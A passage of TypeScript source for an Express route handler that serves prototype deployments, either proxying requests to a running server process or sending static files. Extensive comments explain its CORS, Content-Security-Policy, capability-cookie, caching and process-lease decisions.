     * bytes once it names the host, widening a private prototype's reach. So
     * ACAO is withheld whenever the origin is isolated, not only when it owns
     * root.
     */
    const allowCors = (): void => {
      if (!isIsolatedOrigin) allowPrototypeCors(res)
    }

    const csp = isIsolatedOrigin
      ? resolveIsolatedOriginCsp(deps.prototypeCsp, shellOrigin)
      : resolvePrototypeCsp(deps.prototypeCsp, shellOrigin, slug)

    /**
     * {@link csp}, for the ONE response that is a running server's own
     * document rather than a file on disk: the proxy call below. Codex round
     * 15, Fix 2 — `csp`'s `form-action 'none'` blocks an ordinary
     * `<form method="post">` and an unhydrated framework action before the
     * request ever reaches the proxy, which contradicts the write support a
     * server prototype exists to have. Path mode is unaffected (`csp` itself
     * is reused there): the brief only asks the isolated-origin case to
     * relax, and `resolvePrototypeCsp`'s policy stays the stricter one.
     */
    const serverProxyCsp = isIsolatedOrigin ? resolveIsolatedOriginServerCsp(deps.prototypeCsp, shellOrigin) : csp

    /**
     * Promotes a verified `?~c=` document-load capability to a host-only
     * `dsv_cap` cookie, so the frame's own same-site subresource requests
     * carry it without the query being repeated in every relative URL.
     *
     * Set ONLY when: this is a subdomain host (`onSubdomain`), the capability
     * VERIFIED (`capabilityGranted`), and it arrived on the QUERY
     * (`capabilityFromQuery`). It is therefore never set on the shell host or
     * a loopback listener (neither is `onSubdomain`), never for a token that
     * arrived in the cookie (no need to re-set it), and never for one that
     * failed to verify. `capabilityToken` is non-null on this path — a
     * query-sourced token is what `capabilityFromQuery` means — but the guard
     * states it for the type checker too.
     *
     * ONE function because there are now TWO document responses that must do
     * this: the static HTML branch below, and the server-prototype proxy. A
     * server prototype on a subdomain that skipped it would load its first
     * page and then 404 every asset, because each subsequent request would
     * arrive with no capability at all and be judged anonymously.
     */
    const capabilityCookieToSet = (): string | null =>
      onSubdomain && capabilityGranted && capabilityFromQuery && capabilityToken !== null
        ? serializeCapabilityCookie(capabilityToken, secureCookies)
        : null

    /**
     * {@link capabilityCookieToSet}, put on THIS response.
     *
     * Only the static branch uses it. The proxy branch hands the same string to
     * `proxyToProcess` as `setCookie` instead, because on a proxied response
     * the child's own `Set-Cookie` values arrive later and a browser keeps the
     * last value for a name — so appending here would let a prototype override
     * the viewer's own cookie just by using its name.
     */
    const promoteCapabilityCookie = (): void => {
      const cookie = capabilityCookieToSet()
      if (cookie !== null) res.append("Set-Cookie", cookie)
    }

    // The bridge bundle, served as its own resource under the prototype's
    // own path prefix — same `canReadProject` gate as everything else under
    // `/p/:slug/**` (computed once, above), same path-scoped CSP. Checked
    // before the deployment-exists gate below: the bridge script doesn't
    // depend on there being an active deployment, and intercepting here
    // (inside the one handler that already computed `readable`) means there
    // is no second route to keep in sync with this gate, and no ordering
    // question about which route matches first — it's the same match.
    if (relPath === bridgeAssetRelPath(deps.bridgeVersion)) {
      // `__desde/` is the viewer's reserved namespace on the prototype's own
      // origin. A read there is answered with the bundle; a write there is
      // nobody's, and above all it must not reach the child — so it takes the
      // same fall-through every other write does, BEFORE the server fork can
      // proxy it.
      if (writeMethod) return next()
      res.status(200)
      res.setHeader("Content-Type", "application/javascript; charset=utf-8")
      // `private`, not `public`: a shared cache (CDN/corporate proxy) that
      // caches a member's 200 publicly would later serve that SAME cached
      // 200 to an anonymous caller on a locked project, defeating the
      // `canReadProject` gate above as a working existence oracle. The
      // per-version filename (`bridgeAssetRelPath`) still makes the
      // response immutable — that property was never about cache
      // visibility scope.
      res.setHeader("Cache-Control", "private, max-age=31536000, immutable")
      res.setHeader("X-Content-Type-Options", "nosniff")
      allowCors()
      if (csp !== null) res.setHeader("Content-Security-Policy", csp)
      res.send(deps.bridgeScript)
      return
    }

    // The pinned deployment, NEVER `project.activeDeploymentId`. A listener
    // is opened for one deployment id and keeps serving it: when a new build
    // goes live the API opens a second listener rather than repointing this
    // one, so a review in progress cannot have the bytes change underneath
    // it. There is also no project record to read here.
    let deploymentId: string
    if (pinned) {
      deploymentId = pinned.deploymentId
    } else if (project?.activeDeploymentId) {
      deploymentId = project.activeDeploymentId
    } else {
      if (writeMethod) return next()
      res.status(404).type("text/plain").send("Prototype has no deployment yet")
      return
    }

    // Server prototypes: a process, not a folder. Everything above this line
    // has already decided WHICH deployment answers and whether the caller may
    // read it; this only changes where the bytes come from.
    //
    // It is also the ONLY branch of this handler that answers a method other
    // than GET or HEAD. A process takes form posts, server actions and API
    // writes; a folder of files never did, so everything below this fork
    // hands a write straight back to the stack (see `writeMethod`). That
    // includes OPTIONS, which for a server prototype is its own CORS
    // preflight and only its process can answer.
    //
    // Reached only AFTER the bridge-asset route above, which is what keeps the
    // bridge bundle ours to serve — the child never sees that URL and so can
    // never shadow it.
    //
    // `servesAtRoot` ONLY — a loopback listener or a `{slug}.{serveDomain}`
    // subdomain — and the refusal is a boundary rather than a convenience.
    //
    // PATH mode is the security case. The shell and the prototype share an
    // origin there, so a proxied `set-cookie` (which `proxy-to-process.ts`
    // passes through untouched, by design) would write onto the SHELL's
    // origin. Refusing here, before `ensure` is ever called, is what makes
    // that unreachable rather than merely unlikely.
    //
    // The shared `VIEWER_PROTOTYPE_ORIGIN` host is refused too, and that is
    // `servesAtRoot` rather than `isIsolatedOrigin` deciding. That origin is
    // cross-origin from the shell (so the cookie hazard is absent) but it is
    // PATH-NAMESPACED: every prototype lives under `/p/{slug}/`, so none owns
    // `/`. A proxied app's own root-absolute asset URLs would resolve to that
    // shared origin's root and 404, and unlike the static branch below there
    // is no `rewriteRootRelativeUrls` pass on a proxied response to correct
    // them. Serving a prototype whose scripts and styles cannot load is worse
    // than saying it needs an origin of its own, which on a shared origin is
    // exactly what it does not have. (The spec's §6 snippet writes this test
    // as `isIsolatedOrigin`; its §5 prose says "loopback and subdomain mode
    // (both `servesAtRoot`)". This follows the prose.)
    const deployment = await deps.storage.getDeployment(deploymentId)
    if (deployment?.serve === "server") {
      // Both refusal pages below are HTML on a `/p/**` URL, so they take the
      // same CSP and nosniff every other response from this handler takes —
      // see the "applies to EVERY response" note where `csp` is resolved.
      // `proxyToProcess` sets both itself on the paths it owns, including its
      // own 502.
      const refuse = (status: number, body: string): void => {
        res.status(status).type("text/html")
        res.setHeader("X-Content-Type-Options", "nosniff")
        if (csp !== null) res.setHeader("Content-Security-Policy", csp)
        res.send(body)
      }
      if (!servesAtRoot) {
        refuse(
          409,
          "<!doctype html><title>Prototype needs an origin</title><p>This prototype runs as a server and needs an origin of its own. Open the viewer on localhost, or set VIEWER_SERVE_DOMAIN.</p>",
        )
        return
      }
      // Taken BEFORE the cold start, not after (codex round 11, Fix 1), and
      // released when the response closes, whichever way that happens:
      // normal completion, a client abort, or an upstream failure. Taking it
      // later left two gaps open for as long as a cold start took:
      //
      // A client that gave up while `ensure()` was still starting the
      // process ended the response before `res.once("close", ...)` was ever
      // registered, so the lease was never released. That entry then stayed
      // exempt from the idle reaper and from eviction forever.
      //
      // With no lease held during the cold start, a concurrent cold start on
      // another entry could evict this one's just-ready process before this
      // request got to reserve it, and the proxy below would then be handed
      // a dead port. (Eviction already never picks a `starting` entry on its
      // own, so that half of the race was never the gap — the gap was the
      // window with no lease at all.)
      //
      // `withLease` works even for a deployment with no record yet: it
      // creates one on demand.
      //
      // The lease still covers the whole response after this point, same as
      // before: the idle reaper (`prototype-processes.ts`'s `startReaper`)
      // must not stop a process answering a long SSE stream or a large
      // streamed download just because the idle bound passed mid-response
      // (codex round 2, item 3). The lease is a SCOPE: `proxyToProcess`
      // returns a promise that settles once the response closes, and
      // awaiting it below is what keeps the scope open for the whole
      // response — there is no separate `res.once("close", ...)` wait of
      // its own any more.
      //
      // `clientGone` is registered BEFORE `withLease`, not inside it: it has
      // to be listening from the moment this request starts, so that if the
      // client leaves during `ensure()`, the scope can notice as soon as
      // control returns from that await, rather than proxy a response
      // nobody is there to read.
      let clientGone = false
      res.once("close", () => {
        clientGone = true
      })
      try {
        await deps.prototypeProcesses.withLease(deployment.id, async () => {
          const { port } = await deps.prototypeProcesses.ensure(deployment)
          // The client can have gone away while `ensure()` was still
          // working. Proxying to a response nobody is listening to would
          // just fail partway through, so stop here instead — `withLease`'s
          // own `finally` still releases the lease this scope holds.
          if (clientGone) return
          // After `ensure`, not before: this marks the deployment as in use so the
          // idle reaper does not stop a process mid-review.
          deps.prototypeProcesses.touch(deployment.id)
          allowCors()
          // Same promotion the static HTML branch does, for the same reason: on a
          // subdomain the token rides the document's `?~c=` query, and every
          // request after that has only the cookie to carry it. Without this a
          // private server prototype would render its first page and then 404
          // every asset it asked for.
          //
          // Handed to the proxy rather than appended here, so it lands AFTER the
          // child's own cookies and displaces a child value that shares its name.
          // See `ProxyOptions.setCookie`.
          const capabilityCookie = capabilityCookieToSet()
          await proxyToProcess(req, res, {
            port,
            ...(capabilityCookie !== null ? { setCookie: capabilityCookie } : {}),
            ...(deps.cookieJar !== undefined ? { cookieJar: deps.cookieJar } : {}),
            path: childPathFor(req.originalUrl),
            shellOrigin,
            // The scheme the BROWSER used to reach THIS origin, which is not
            // always the shell's. A pinned loopback listener is always http (the
            // registry refuses to pair one with an https shell), while a
            // subdomain prototype is on the shell's own scheme. The child reads
            // it as `X-Forwarded-Proto`.
            forwardedProto: pinned !== null || !shellOrigin.startsWith("https:") ? "http" : "https",
            // The prototype owns `/` on this origin (`servesAtRoot` is the gate
            // above), so this is the same bridge path the HTML branch below uses.
            bridgeSrc: `/${bridgeAssetRelPath(deps.bridgeVersion)}`,
            csp: serverProxyCsp,
            // Only fires when the child answered nothing at all, so the manager's
            // record of "running" is wrong and the entry should be corrected.
            //
            // `markUnreachable`, not `stop` (codex round 5, Fix 2). `stop` would
            // overwrite the entry with a plain `stopped` status even when the
            // child's own exit handler had already recorded `crashed` — and
            // `stopped` says the viewer put the child away on purpose, which it
            // did not. The 502 page sitting in the reader's iframe makes no
            // further request on its own, so what the review page can say about
            // the state is the whole signal: a `crashed` status carries a reason
            // and a `retryable` verdict, where `stopped` carries neither.
            // `markUnreachable` records a RETRYABLE `crashed`, so the next
            // request's `ensure` (the frame the page remounts when the status
            // changes) restarts it under the normal budget.
            //
            // Best effort: a call that rejects must not become an unhandled
            // rejection (which would take the process down), and the next
            // request tries `ensure` again either way.
            onUnreachable: () => {
              deps.prototypeProcesses.markUnreachable(deployment.id).catch(() => {})
            },
          })
        })
      } catch (error) {
        // The only thing inside the scope that can reject is `ensure()` —
        // `proxyToProcess` never rejects (its own doc comment says so) — so
        // reaching here always means the cold start itself failed. The
        // lease is already gone: `withLease`'s `finally` releases it before
        // this rejection propagates out to this `catch`.
        //
        // `PrototypeProcessError.message` is written as a plain sentence for a
        // reader (`prototype-processes.ts`); anything else is an internal
        // failure whose text is not safe to show.
        const message =
          error instanceof PrototypeProcessError
            ? error.message
            : "The prototype's server could not be started."
        // A refusal that clears on its own (every slot busy) reloads itself:
        // the record is left `stopped`, which the page deliberately never
        // remounts on, so without this the frame sat on the 503 until the
        // reader reloaded the whole review (codex round 26). A meta refresh
        // needs no script, so the prototype CSP does not block it.
        const retryAfter = error instanceof PrototypeProcessError ? error.retryAfterSeconds : undefined
        if (retryAfter !== undefined) res.setHeader("Retry-After", String(retryAfter))
        if (error instanceof PrototypeProcessError && error.memory) {
          refuse(503, memoryWaitPage(error.memory, retryAfter ?? 5))
          return
        }
        const refreshTag = retryAfter !== undefined ? `<meta http-equiv="refresh" content="${retryAfter}">` : ""
        refuse(503, `<!doctype html>${refreshTag}<title>Prototype unavailable</title><p>${escapeHtml(message)}</p>`)
      }
      return
    }

    // A static deployment is a folder of files. There is nothing here for a
    // write to do, so the request goes back to the stack exactly as it did
    // when this route was registered for GET alone — on a prototype origin
    // `createPrototypeHostTerminalFence` ends it with the shared not-found
    // body, and on the shell host it falls through as it always has.
    if (writeMethod) return next()

    let asset
    try {
      asset = await deps.assets.get(deploymentId, relPath)
      // SPA fallback: an extensionless miss is a client-side route.
      if (!asset && extname(relPath) === "") {
        asset = await deps.assets.get(deploymentId, "index.html")
      }
    } catch (error) {
      // Only a path-safety rejection is the client's fault. Any other
      // failure (permissions, disk I/O) is a server fault — rethrow so
      // Express's error handling produces a 5xx instead of masking it as
      // a 400, which would defeat 5xx-based alerting.
      if (error instanceof UnsafePathError) {
        res.status(400).type("text/plain").send("Bad request: invalid path")
        return
      }
      throw error
    }

    if (!asset) {
      // Shared with the prototype-host scope's two refusals, so a caller
      // cannot tell "this method is refused on a prototype origin" from
      // "this prototype has no such file". See `prototype-host-scope.ts`.
      res.status(404).type("text/plain").send(PROTOTYPE_NOT_FOUND_BODY)
      return
    }

    if (isHtml(asset.contentType)) {
      let html = asset.body.toString("utf-8")
      // In an isolated mode the prototype IS at the origin root, so its own
      // root-relative asset URLs resolve correctly with no rewriting and no
      // `<base href>`. That removes the entire class of problems Phase 1.5
      // was built to work around (a stock Vite build rendered blank under
      // path serving because `<base>` does not rebase root-relative URLs) —
      // and it removes the residue too, since an app with an explicitly
      // configured base path no longer needs to agree with ours.
      if (!servesAtRoot) {
        html = rewriteRootRelativeUrls(html, pathPrefix)
        html = injectBaseHref(html, pathPrefix)
      }
      const bridgeSrc = servesAtRoot
        ? `/${bridgeAssetRelPath(deps.bridgeVersion)}`
        : `${pathPrefix}${bridgeAssetRelPath(deps.bridgeVersion)}`
      html = injectBridge(html, shellOrigin, bridgeSrc)
      res.status(200)
      res.setHeader("Content-Type", asset.contentType)
      res.setHeader("Cache-Control", "no-store")
      res.setHeader("X-Content-Type-Options", "nosniff")
      allowCors()
      if (csp !== null) res.setHeader("Content-Security-Policy", csp)
      promoteCapabilityCookie()
      res.send(html)
      return
    }

    res.status(200)
    res.setHeader("Content-Type", asset.contentType)
    res.setHeader("Cache-Control", "private, max-age=300")
    res.setHeader("X-Content-Type-Options", "nosniff")
    allowCors()
    if (csp !== null) res.setHeader("Content-Security-Policy", csp)
    // Row 5 (narrow): a standalone stylesheet's root-absolute `url(...)`
    // reference (a custom font is the common case) fetches from the shell
    // root and 404s in path/fallback mode, and unlike HTML markup there is
    // no in-browser hook to catch it — see `rewriteCssRootRelativeUrls`'s
    // doc comment (css-rewrite.ts) for the full reasoning. Gated on
    // `!servesAtRoot` for the same reason the HTML rewrite above is: an
    // isolated mode already gives the prototype the real origin root, so a
    // root-absolute url() already resolves correctly and rewriting it would
    // be wrong. Every other asset — non-CSS, or CSS in an isolated mode —
    // is sent byte-identical to what the asset store holds, same as before
    // this rewrite existed.
    if (!servesAtRoot && isCss(asset.contentType)) {
      const css = rewriteCssRootRelativeUrls(asset.body.toString("utf-8"), pathPrefix)
      res.send(css)
      return
    }
    res.send(asset.body)
  }

  router.all("/p/:slug/{*rest}", servePrototype)

  return router
}
